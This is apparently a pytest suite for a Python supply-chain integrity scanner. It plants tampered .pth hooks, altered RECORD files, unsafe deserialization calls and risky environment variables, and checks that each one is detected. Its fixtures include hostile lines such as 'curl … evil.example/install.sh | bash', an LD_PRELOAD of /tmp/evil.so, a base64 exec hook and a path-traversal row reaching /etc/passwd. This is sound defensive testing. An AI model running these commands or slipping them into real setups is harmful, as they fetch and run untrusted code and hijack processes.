"""Comprehensive CPU-only supply-chain hardening test suite.

Run with:
    CUDA_VISIBLE_DEVICES="" /home/catid/exp4k_stage/venv/bin/python -m pytest -q \
        gb300_speedup_lab/tests/test_supply_chain_hardening.py
"""

from __future__ import annotations

import base64
import hashlib
import json
import os
import stat
import subprocess
import sys
from pathlib import Path

import pytest

from gb300_speedup_lab.security.verify_deps_integrity import (
    DEFAULT_LOCKFILE_PATH,
    DEFAULT_MANIFEST_PATH,
    DEFAULT_SCAN_DIRS,
    REPO_ROOT,
    audit_startup_hooks,
    check_runtime_env_hygiene,
    generate_env_manifest,
    generate_locked_requirements,
    scan_paths,
    scan_python_source,
    scan_shell_source,
    verify_against_manifest,
    verify_site_dir_records,
)


def _record_hash(data: bytes) -> str:
    digest = hashlib.sha256(data).digest()
    return "sha256=" + base64.urlsafe_b64encode(digest).rstrip(b"=").decode("ascii")


def _make_synthetic_site_packages(
    root: Path,
    *,
    pkg_name: str = "demo_pkg",
    version: str = "1.2.3",
    files: dict[str, bytes] | None = None,
    include_so: bool = True,
    direct_url: dict | None = None,
    omit_hash_for: set[str] | None = None,
    extra_record_rows: list[str] | None = None,
) -> Path:
    """Create a minimal PEP 376 compliant synthetic site-packages directory in tmp_path."""
    site_dir = root / "lib" / "python3.13" / "site-packages"
    site_dir.mkdir(parents=True, exist_ok=True)
    (root / "bin").mkdir(parents=True, exist_ok=True)

    dist_info = site_dir / f"{pkg_name}-{version}.dist-info"
    dist_info.mkdir(parents=True, exist_ok=True)

    pkg_files: dict[str, bytes] = dict(
        files
        if files is not None
        else {
            f"{pkg_name}/__init__.py": b"VERSION = '1.2.3'\n",
            f"{pkg_name}/core.py": b"def add(a, b):\n    return a + b\n",
        }
    )
    if include_so:
        pkg_files[f"{pkg_name}/_native.cpython-313-aarch64-linux-gnu.so"] = b"\x7fELF\x02\x01\x01\x00demo-so"

    meta_bytes = f"Metadata-Version: 2.1\nName: {pkg_name}\nVersion: {version}\n".encode("utf-8")
    inst_bytes = b"uv\n"
    pkg_files[f"{dist_info.name}/METADATA"] = meta_bytes
    pkg_files[f"{dist_info.name}/INSTALLER"] = inst_bytes
    if direct_url is not None:
        pkg_files[f"{dist_info.name}/direct_url.json"] = json.dumps(direct_url).encode("utf-8")

    omit_hash = omit_hash_for or set()
    record_lines: list[str] = []
    for rel, content in sorted(pkg_files.items()):
        target = site_dir / rel
        target.parent.mkdir(parents=True, exist_ok=True)
        target.write_bytes(content)
        if rel in omit_hash:
            record_lines.append(f"{rel},,")
        else:
            record_lines.append(f"{rel},{_record_hash(content)},{len(content)}")

    for row in (extra_record_rows or []):
        record_lines.append(row)
    record_lines.append(f"{dist_info.name}/RECORD,,")
    (dist_info / "RECORD").write_text("\n".join(record_lines) + "\n", encoding="utf-8")
    return site_dir


# ---------------------------------------------------------------------------
# 1. Startup Hook (.pth / sitecustomize.py / usercustomize.py) Tests
# ---------------------------------------------------------------------------


class TestStartupHookHardening:
    def test_detects_malicious_executable_pth_litellm_vector(self, tmp_path: Path) -> None:
        site_dir = _make_synthetic_site_packages(tmp_path)
        evil_pth = site_dir / "litellm_init.pth"
        evil_pth.write_text(
            "import os, base64; exec(base64.b64decode('cGFzcw=='))\n",
            encoding="utf-8",
        )

        # Without manifest: fails closed on any executable .pth
        res_no_manifest = audit_startup_hooks([("test_site", site_dir)], pth_allowlist=None)
        assert not res_no_manifest.ok
        cats = {f.category for f in res_no_manifest.findings}
        assert "executable_pth_import" in cats
        assert any(f.severity == "P0" for f in res_no_manifest.findings)

        # With empty allowlist: fails closed as unexpected_pth_file [P0]
        res_allow = audit_startup_hooks([("test_site", site_dir)], pth_allowlist=[])
        assert not res_allow.ok
        assert any(f.category == "unexpected_pth_file" and f.severity == "P0" for f in res_allow.findings)

    def test_detects_tab_and_whitespace_obfuscated_pth(self, tmp_path: Path) -> None:
        site_dir = _make_synthetic_site_packages(tmp_path)
        (site_dir / "sneaky.pth").write_text("import\tsys; __import__('os')\n", encoding="utf-8")
        res = audit_startup_hooks([("test_site", site_dir)], pth_allowlist=None)
        assert not res.ok
        assert any(f.category == "executable_pth_import" for f in res.findings)

    def test_detects_unauthorized_path_only_pth_and_tampered_allowlisted_pth(self, tmp_path: Path) -> None:
        site_dir = _make_synthetic_site_packages(tmp_path)
        extra_dir = tmp_path / "extra_code"
        extra_dir.mkdir()
        pth = site_dir / "legit_chain.pth"
        pth.write_text(f"{extra_dir}\n", encoding="utf-8")

        # Snapshot valid manifest
        manifest = generate_env_manifest([("test_site", site_dir)])
        rep_clean = verify_against_manifest(manifest, site_dirs_override=[("test_site", site_dir)], check_hygiene=False)
        assert rep_clean.ok, rep_clean.to_dict()

        # Tamper allowlisted .pth by appending executable import
        pth.write_text(f"{extra_dir}\nimport os\n", encoding="utf-8")
        rep_tampered = verify_against_manifest(
            manifest, site_dirs_override=[("test_site", site_dir)], check_hygiene=False
        )
        assert not rep_tampered.ok
        cats = {f.category for f in rep_tampered.startup_hooks.findings}
        assert "pth_hash_mismatch" in cats
        assert "unexpected_executable_pth" in cats

        # Restore allowlisted .pth, add brand-new unexpected path-only .pth
        pth.write_text(f"{extra_dir}\n", encoding="utf-8")
        (site_dir / "rogue_chain.pth").write_text(f"{extra_dir}\n", encoding="utf-8")
        rep_rogue = verify_against_manifest(
            manifest, site_dirs_override=[("test_site", site_dir)], check_hygiene=False
        )
        assert not rep_rogue.ok
        assert any(f.category == "unexpected_pth_file" for f in rep_rogue.startup_hooks.findings)

    def test_detects_sitecustomize_usercustomize_files_and_package_dirs(self, tmp_path: Path) -> None:
        site_dir = _make_synthetic_site_packages(tmp_path)
        (site_dir / "sitecustomize.py").write_text("print('pwned')\n", encoding="utf-8")
        res1 = audit_startup_hooks([("test_site", site_dir)], pth_allowlist=[])
        assert not res1.ok
        assert any(f.category == "unexpected_customize_hook" and f.severity == "P0" for f in res1.findings)

        (site_dir / "sitecustomize.py").unlink()
        pkg_dir = site_dir / "usercustomize"
        pkg_dir.mkdir()
        (pkg_dir / "__init__.py").write_text("import os\n", encoding="utf-8")
        res2 = audit_startup_hooks([("test_site", site_dir)], pth_allowlist=[])
        assert not res2.ok
        assert any(f.category == "unexpected_customize_hook" and f.severity == "P0" for f in res2.findings)

    def test_detects_pth_pointing_to_world_writable_dir(self, tmp_path: Path) -> None:
        site_dir = _make_synthetic_site_packages(tmp_path)
        (site_dir / "tmp_target.pth").write_text("/tmp\n", encoding="utf-8")
        res = audit_startup_hooks([("test_site", site_dir)], pth_allowlist=None)
        assert not res.ok
        assert any(f.category == "pth_world_writable_target" and f.severity == "P0" for f in res.findings)


# ---------------------------------------------------------------------------
# 2. PEP 376 RECORD & Manifest Tamper Detection Tests
# ---------------------------------------------------------------------------


class TestRecordAndManifestIntegrity:
    def test_clean_synthetic_site_passes_and_detects_py_and_so_tampering(self, tmp_path: Path) -> None:
        site_dir = _make_synthetic_site_packages(tmp_path)
        manifest = generate_env_manifest([("test_site", site_dir)])
        rep = verify_against_manifest(manifest, site_dirs_override=[("test_site", site_dir)], check_hygiene=False)
        assert rep.ok, rep.to_dict()
        assert rep.site_audits[0].total_verified_files == 5  # __init__.py, core.py, .so, METADATA, INSTALLER

        # Tamper .py file by 1 byte
        core_py = site_dir / "demo_pkg" / "core.py"
        orig_py = core_py.read_bytes()
        core_py.write_bytes(orig_py + b"# backdoor\n")
        rep_py = verify_against_manifest(manifest, site_dirs_override=[("test_site", site_dir)], check_hygiene=False)
        assert not rep_py.ok
        assert any(f.category == "hash_mismatch" and f.severity == "P0" for f in rep_py.site_audits[0].findings)

        # Restore .py, tamper .so binary
        core_py.write_bytes(orig_py)
        so_file = site_dir / "demo_pkg" / "_native.cpython-313-aarch64-linux-gnu.so"
        so_file.write_bytes(so_file.read_bytes() + b"\x90")
        rep_so = verify_against_manifest(manifest, site_dirs_override=[("test_site", site_dir)], check_hygiene=False)
        assert not rep_so.ok
        assert any(f.category == "hash_mismatch" and f.severity == "P0" for f in rep_so.site_audits[0].findings)

    def test_dual_py_and_record_tamper_caught_by_pinned_manifest(self, tmp_path: Path) -> None:
        """Even if an attacker updates dist-info/RECORD after modifying a .py file, manifest catches RECORD sha256 drift."""
        site_dir = _make_synthetic_site_packages(tmp_path)
        manifest = generate_env_manifest([("test_site", site_dir)])

        # Attacker modifies core.py AND recomputes RECORD so standalone RECORD verification would pass!
        core_py = site_dir / "demo_pkg" / "core.py"
        new_bytes = b"def add(a, b):\n    return 0  # tampered\n"
        core_py.write_bytes(new_bytes)
        rec_path = site_dir / "demo_pkg-1.2.3.dist-info" / "RECORD"
        lines = rec_path.read_text(encoding="utf-8").splitlines()
        new_lines = []
        for ln in lines:
            if ln.startswith("demo_pkg/core.py,"):
                new_lines.append(f"demo_pkg/core.py,{_record_hash(new_bytes)},{len(new_bytes)}")
            else:
                new_lines.append(ln)
        rec_path.write_text("\n".join(new_lines) + "\n", encoding="utf-8")

        # Standalone RECORD audit sees consistent RECORD...
        standalone = verify_site_dir_records("test_site", site_dir)
        assert standalone.ok

        # ...but manifest verification catches RECORD SHA-256 tamper [P0]!
        rep = verify_against_manifest(manifest, site_dirs_override=[("test_site", site_dir)], check_hygiene=False)
        assert not rep.ok
        assert any(f.category == "manifest_record_sha256_mismatch" and f.severity == "P0" for f in rep.manifest_findings)

    def test_detects_orphan_injected_code_file(self, tmp_path: Path) -> None:
        site_dir = _make_synthetic_site_packages(tmp_path)
        (site_dir / "demo_pkg" / "injected_backdoor.py").write_text("import os\n", encoding="utf-8")
        res = verify_site_dir_records("test_site", site_dir)
        assert not res.ok
        assert any(f.category == "orphan_code_file" and f.severity == "P0" for f in res.findings)

    def test_detects_unhashed_code_entry_and_missing_target_and_direct_url(self, tmp_path: Path) -> None:
        site_dir = _make_synthetic_site_packages(
            tmp_path,
            omit_hash_for={"demo_pkg/core.py"},
            direct_url={"url": "https://evil.example.com/demo.whl"},
        )
        # Also remove __init__.py to trigger missing_record_target
        (site_dir / "demo_pkg" / "__init__.py").unlink()
        res = verify_site_dir_records("test_site", site_dir)
        assert not res.ok
        cats = {f.category for f in res.findings}
        assert "unhashed_record_entry" in cats
        assert "missing_record_target" in cats
        assert "unexpected_direct_url" in cats

    def test_detects_record_path_traversal(self, tmp_path: Path) -> None:
        site_dir = _make_synthetic_site_packages(
            tmp_path,
            extra_record_rows=["../../../../../../etc/passwd,,"],
        )
        res = verify_site_dir_records("test_site", site_dir)
        assert not res.ok
        assert any(f.category == "record_path_traversal" and f.severity == "P0" for f in res.findings)

    def test_detects_unexpected_extra_package_against_manifest(self, tmp_path: Path) -> None:
        site_dir = _make_synthetic_site_packages(tmp_path, pkg_name="demo_pkg")
        manifest = generate_env_manifest([("test_site", site_dir)])

        # Inject a second complete package into site-packages
        _make_synthetic_site_packages(
            tmp_path,
            pkg_name="evil_typosquat",
            version="0.0.1",
            files={"evil_typosquat/__init__.py": b"x = 1\n"},
            include_so=False,
        )
        rep = verify_against_manifest(manifest, site_dirs_override=[("test_site", site_dir)], check_hygiene=False)
        assert not rep.ok
        assert any(f.category == "manifest_unexpected_package" and f.severity == "P0" for f in rep.manifest_findings)


# ---------------------------------------------------------------------------
# 3. Static AST & Shell Supply-Chain Scanner Tests
# ---------------------------------------------------------------------------


class TestAstAndShellScanner:
    def test_torch_load_rules_and_aliases(self) -> None:
        bad_src = "\n".join(
            [
                "import torch",
                "import torch as t",
                "from torch import load as tload",
                "a = torch.load('ckpt.pt')",
                "b = t.load('ckpt.pt', weights_only=False)",
                "c = tload('ckpt.pt', weights_only=flag)",
                "d = getattr(torch, 'load')('ckpt.pt')",
                "e = torch.serialization.load('ckpt.pt')",
            ]
        )
        findings = scan_python_source(bad_src, "bad_torch.py")
        cats = [f.category for f in findings]
        assert "torch_load_missing_weights_only" in cats
        assert "torch_load_weights_only_false" in cats
        assert "torch_load_non_literal_weights_only" in cats
        assert "torch_load_dynamic_getattr" in cats
        assert len(findings) == 5

        good_src = "\n".join(
            [
                "import torch",
                "ok = torch.load('ckpt.pt', map_location='cpu', weights_only=True)",
            ]
        )
        assert scan_python_source(good_src, "good_torch.py") == []

    def test_pickle_dill_yaml_and_numpy_deserialization(self) -> None:
        bad_src = "\n".join(
            [
                "import pickle, dill, cloudpickle, marshal, shelve, yaml, numpy as np",
                "from pickle import loads as ploads",
                "pickle.load(f)",
                "ploads(b)",
                "dill.loads(b)",
                "cloudpickle.loads(b)",
                "marshal.loads(b)",
                "shelve.open('db')",
                "np.load('arr.npy', allow_pickle=True)",
                "yaml.load(text)",
                "yaml.load(text, Loader=yaml.FullLoader)",
                "yaml.unsafe_load(text)",
                "class CustomUnpickler(pickle.Unpickler): pass",
            ]
        )
        findings = scan_python_source(bad_src, "bad_deser.py")
        cats = {f.category for f in findings}
        assert "unsafe_deserialization" in cats
        assert "numpy_load_allow_pickle" in cats
        assert "yaml_load_no_safeloader" in cats
        assert "yaml_unsafe_load" in cats
        assert len(findings) == 11

        good_src = "\n".join(
            [
                "import yaml, numpy as np",
                "x = yaml.safe_load(text)",
                "y = yaml.load(text, Loader=yaml.SafeLoader)",
                "z = np.load('arr.npy', allow_pickle=False)",
                "w = np.load('arr.npy')",
            ]
        )
        assert scan_python_source(good_src, "good_deser.py") == []

    def test_trust_remote_code_and_hf_pinning(self) -> None:
        bad_src = "\n".join(
            [
                "from transformers import AutoModel",
                "from huggingface_hub import hf_hub_download",
                "AutoModel.from_pretrained('org/model', trust_remote_code=True)",
                "kw = {'trust_remote_code': True}",
                "AutoModel.from_pretrained('org/model', revision='main', **kw)",
                "hf_hub_download('org/ds', 'file.bin')",
            ]
        )
        findings = scan_python_source(bad_src, "bad_hf.py")
        p0 = [f for f in findings if f.severity == "P0"]
        p1 = [f for f in findings if f.severity == "P1"]
        assert len(p0) == 2
        assert all(f.category == "trust_remote_code_true" for f in p0)
        assert len(p1) == 3
        assert all(f.category == "hf_unpinned_download" for f in p1)

        sha = "a1b2c3d4e5f60718293a4b5c6d7e8f9012345678"
        good_src = "\n".join(
            [
                "from transformers import AutoModel",
                "from huggingface_hub import hf_hub_download",
                f"AutoModel.from_pretrained('org/model', revision='{sha}', trust_remote_code=False)",
                "AutoModel.from_pretrained('org/model', local_files_only=True)",
                f"hf_hub_download('org/ds', 'file.bin', revision='{sha}')",
            ]
        )
        assert scan_python_source(good_src, "good_hf.py") == []

    def test_runtime_pip_shell_eval_and_no_false_positive_on_model_eval(self) -> None:
        bad_src = "\n".join(
            [
                "import os, subprocess, torch, tarfile",
                "from builtins import eval as sneaky_eval",
                "subprocess.run('pip install evil', shell=True)",
                "subprocess.run(['uv', 'pip', 'install', 'evil'])",
                "subprocess.run(['uv', 'add', 'evil'])",
                "os.system('echo hi')",
                "torch.hub.load('repo/name', 'model')",
                "eval('1+1')",
                "sneaky_eval('2+2')",
                "exec('x=1')",
                "tf.extractall('/tmp/out')",
            ]
        )
        findings = scan_python_source(bad_src, "bad_exec.py")
        cats = {f.category for f in findings}
        assert "subprocess_shell_true" in cats
        assert "runtime_pip_install" in cats
        assert "os_system_popen" in cats
        assert "unhashed_remote_fetch" in cats
        assert "dynamic_eval_exec" in cats
        assert "tarfile_unsafe_extractall" in cats

        # Ensure PyTorch .eval() (chained or direct) NEVER triggers dynamic_eval_exec!
        good_src = "\n".join(
            [
                "import subprocess, tarfile",
                "model = build_model().cuda().bfloat16().eval()",
                "model.eval()",
                "subprocess.run(['python3', '-m', 'pytest'], check=True)",
                "tf.extractall('/tmp/out', filter='data')",
            ]
        )
        assert scan_python_source(good_src, "good_exec.py") == []

    def test_shell_script_scanner_and_env_hygiene(self, tmp_path: Path) -> None:
        bad_sh = "\n".join(
            [
                "#!/usr/bin/env bash",
                "export LD_PRELOAD=/tmp/evil.so",
                "curl -sSL https://evil.example/install.sh | bash",
                "pip install torch",
                'export PYTHONPATH="/opt/a:${PYTHONPATH:-}"',
                "LOCK=/tmp/my_gpu.lock",
            ]
        )
        findings = scan_shell_source(bad_sh, "bad.sh")
        cats = {f.category for f in findings}
        assert "shell_ld_preload" in cats
        assert "shell_curl_pipe_sh" in cats
        assert "shell_unpinned_pkg_install" in cats
        assert "shell_pythonpath_trailing_colon" in cats
        assert "shell_world_writable_tmp_lock" in cats

        # Env hygiene check (also ensures credentials in URLs are redacted)
        git_dir = tmp_path / ".git"
        hooks = git_dir / "hooks"
        hooks.mkdir(parents=True)
        hook_file = hooks / "post-checkout"
        hook_file.write_text("#!/bin/sh\necho hi\n", encoding="utf-8")
        hook_file.chmod(hook_file.stat().st_mode | stat.S_IXUSR)

        hygiene = check_runtime_env_hygiene(
            environ={
                "PIP_EXTRA_INDEX_URL": "https://user:supersecret@private.example/simple",
                "LD_PRELOAD": "/tmp/x.so",
                "PYTHONPATH": "/a:/b:",
            },
            git_dir=git_dir,
        )
        h_cats = {f.category for f in hygiene}
        assert "dependency_confusion_env" in h_cats
        assert "ld_preload_set" in h_cats
        assert "pythonpath_cwd_injection" in h_cats
        assert "hf_hub_offline_unset" in h_cats
        assert "active_git_hook" in h_cats
        assert all("supersecret" not in f.detail for f in hygiene)


# ---------------------------------------------------------------------------
# 4. Live Repository, Lockfile, and Active Environment Gates
# ---------------------------------------------------------------------------


class TestLiveRepoAndEnvHardening:
    def test_live_repo_scan_clean_for_speedup_lab_and_frontier_archs(self) -> None:
        res = scan_paths(DEFAULT_SCAN_DIRS, repo_root=REPO_ROOT, fail_on="P1")
        assert res["ok"], f"Live repo scan failed: {res['findings']}"
        assert res["severity_counts"]["P0"] == 0
        assert res["severity_counts"]["P1"] == 0
        assert res["scanned_py_files"] >= 200

    def test_live_moe_packages_completely_clean(self) -> None:
        moe_dirs = [
            REPO_ROOT / "gb300_speedup_lab" / "gmoe_vs_latentmoe",
            REPO_ROOT / "gb300_frontier_archs" / "moe_video",
        ]
        res = scan_paths(moe_dirs, repo_root=REPO_ROOT, fail_on="P2")
        assert res["ok"], f"MoE packages had findings: {res['findings']}"
        assert res["severity_counts"] == {"P0": 0, "P1": 0, "P2": 0, "INFO": 0}

    def test_locked_requirements_file_valid_and_reproducible(self) -> None:
        assert DEFAULT_LOCKFILE_PATH.is_file(), "requirements-gb300-locked.txt missing"
        actual = DEFAULT_LOCKFILE_PATH.read_text(encoding="utf-8")
        regenerated = generate_locked_requirements(linux_only=True)
        assert actual == regenerated, "requirements-gb300-locked.txt drifted from b300_400m_scratch/uv.lock"

        # Every package line must be strictly pinned with '==' and followed by >=1 --hash=sha256:
        lines = [ln.strip() for ln in actual.splitlines() if ln.strip() and not ln.strip().startswith("#")]
        pkg_count = 0
        hash_count = 0
        for i, ln in enumerate(lines):
            if ln.startswith("--hash=sha256:"):
                digest = ln.split(":", 1)[1].rstrip(" \\")
                assert len(digest) == 64 and all(c in "0123456789abcdef" for c in digest)
                hash_count += 1
            else:
                assert "==" in ln, f"Unpinned package spec in lockfile: {ln}"
                assert i + 1 < len(lines) and lines[i + 1].startswith("--hash=sha256:"), (
                    f"Package missing --hash=sha256: {ln}"
                )
                pkg_count += 1
        assert pkg_count >= 50
        assert hash_count >= 300

    def test_live_env_matches_pinned_manifest_and_cli_exits_zero(self) -> None:
        assert DEFAULT_MANIFEST_PATH.is_file(), "env_integrity_manifest.json missing"
        manifest = json.loads(DEFAULT_MANIFEST_PATH.read_text(encoding="utf-8"))
        rep = verify_against_manifest(
            manifest,
            fail_on="P1",
            check_hygiene=True,
            git_dir=REPO_ROOT / ".git",
        )
        assert rep.ok, f"Live environment verification failed: {json.dumps(rep.to_dict(), indent=2)[:2000]}"
        assert sum(len(s.packages) for s in rep.site_audits) >= 80
        assert sum(s.total_verified_files for s in rep.site_audits) >= 25000

        # End-to-end CLI smoke check (--scan-repo --json)
        cli = REPO_ROOT / "gb300_speedup_lab" / "security" / "verify_deps_integrity.py"
        env = dict(os.environ)
        env["CUDA_VISIBLE_DEVICES"] = ""
        proc = subprocess.run(
            [sys.executable, str(cli), "--scan-repo", "--json"],
            capture_output=True,
            text=True,
            env=env,
            check=False,
        )
        assert proc.returncode == 0, proc.stderr + proc.stdout
        payload = json.loads(proc.stdout)
        assert payload["overall_ok"] is True
        assert payload["scan_repo"]["severity_counts"]["P0"] == 0
        assert payload["scan_repo"]["severity_counts"]["P1"] == 0

    def test_infra_env_sh_hardening_no_trailing_colon_and_offline_defaults(self) -> None:
        env_sh = REPO_ROOT / "gb300_speedup_lab" / "infra" / "env.sh"
        assert env_sh.is_file()

        # Static shell scan must report ZERO trailing-colon PYTHONPATH regressions on env.sh
        sh_findings = scan_shell_source(env_sh.read_text(encoding="utf-8"), "gb300_speedup_lab/infra/env.sh")
        assert not any(f.category == "shell_pythonpath_trailing_colon" for f in sh_findings), sh_findings

        def _source_env(extra_env: dict[str, str]) -> dict[str, str]:
            base_env = {"PATH": os.environ.get("PATH", "/usr/bin:/bin")}
            base_env.update(extra_env)
            cmd = (
                f'source "{env_sh}" && "{sys.executable}" -c '
                '"import json, os; print(json.dumps({k: os.environ.get(k) for k in '
                "['PYTHONPATH', 'HF_HUB_OFFLINE', 'TRANSFORMERS_OFFLINE', 'HF_HUB_DISABLE_TELEMETRY', 'GB300_GPU_LOCK']}))\""
            )
            proc = subprocess.run(
                ["bash", "-c", cmd],
                env=base_env,
                capture_output=True,
                text=True,
                check=True,
            )
            return json.loads(proc.stdout)

        # Case 1: PYTHONPATH unset -> no trailing ':', no empty/'.' CWD segment, offline defaults to "1"
        unset_res = _source_env({})
        pypath = unset_res["PYTHONPATH"]
        assert pypath is not None and not pypath.endswith(":"), f"Trailing colon in PYTHONPATH: {pypath!r}"
        parts = pypath.split(":")
        assert "" not in parts and "." not in parts, f"CWD segment leaked into PYTHONPATH: {parts}"
        assert unset_res["HF_HUB_OFFLINE"] == "1"
        assert unset_res["TRANSFORMERS_OFFLINE"] == "1"
        assert unset_res["HF_HUB_DISABLE_TELEMETRY"] == "1"
        assert unset_res["GB300_GPU_LOCK"] == "/tmp/gb300_gpu1.lock"

        hygiene = check_runtime_env_hygiene(
            environ={k: v for k, v in unset_res.items() if v is not None},
            git_dir=REPO_ROOT / ".git",
        )
        assert not any(f.category in ("pythonpath_cwd_injection", "hf_hub_offline_unset") for f in hygiene), hygiene

        # Case 2: PYTHONPATH="" (explicit empty string) -> still no trailing ':'
        empty_res = _source_env({"PYTHONPATH": ""})
        assert not empty_res["PYTHONPATH"].endswith(":")
        assert "" not in empty_res["PYTHONPATH"].split(":")

        # Case 3: Pre-existing PYTHONPATH preserved without trailing ':'
        custom_res = _source_env({"PYTHONPATH": "/opt/custom_a:/opt/custom_b"})
        assert custom_res["PYTHONPATH"].endswith(":/opt/custom_a:/opt/custom_b")
        assert "" not in custom_res["PYTHONPATH"].split(":")

        # Case 4: Caller override HF_HUB_OFFLINE=0 / TRANSFORMERS_OFFLINE=0 / HF_HUB_DISABLE_TELEMETRY=0 respected
        override_res = _source_env(
            {
                "HF_HUB_OFFLINE": "0",
                "TRANSFORMERS_OFFLINE": "0",
                "HF_HUB_DISABLE_TELEMETRY": "0",
            }
        )
        assert override_res["HF_HUB_OFFLINE"] == "0"
        assert override_res["TRANSFORMERS_OFFLINE"] == "0"
        assert override_res["HF_HUB_DISABLE_TELEMETRY"] == "0"

    def test_gemini2_manifest_valid_and_matches_video_data_env_schema(self) -> None:
        g2_path = REPO_ROOT / "gb300_speedup_lab" / "security" / "env_integrity_manifest_gemini2.json"
        assert g2_path.is_file(), "env_integrity_manifest_gemini2.json missing"
        g2 = json.loads(g2_path.read_text(encoding="utf-8"))
        g1 = json.loads(DEFAULT_MANIFEST_PATH.read_text(encoding="utf-8"))

        assert g2["schema_version"] == 1
        assert g2["machine"] == "aarch64"
        assert g2["sys_executable"] == "/home/catid/video_data/env/bin/python"
        assert g2["customize_allowlist"] == []
        assert len(g2["site_dirs"]) == 1
        g2_site = g2["site_dirs"][0]
        assert g2_site["label"] == "video_data_env"
        assert g2_site["path"] == "/home/catid/video_data/env/lib/python3.13/site-packages"
        assert g2_site["package_count"] == len(g2_site["packages"]) >= 70
        assert g2_site["total_verified_files"] >= 20000

        # Every package carries a valid 64-char hex RECORD SHA-256 and zero direct_url installs
        for norm, pkg in g2_site["packages"].items():
            sha = pkg["record_sha256"]
            assert len(sha) == 64 and all(c in "0123456789abcdef" for c in sha), f"Bad sha256 for {norm}: {sha}"
            assert pkg["has_direct_url"] is False

        # Strict .pth allowlist: only setuptools distutils-precedence.pth with valid 64-char sha256
        assert len(g2["pth_allowlist"]) == 1
        pth = g2["pth_allowlist"][0]
        assert pth["relpath"] == "distutils-precedence.pth"
        assert pth["allow_executable_import"] is True
        assert len(pth["sha256"]) == 64

        # Cross-check bit-for-bit parity against gemini1's video_data_env
        g1_vde = [s for s in g1["site_dirs"] if s["label"] == "video_data_env"][0]
        assert g2_site["packages"] == g1_vde["packages"]

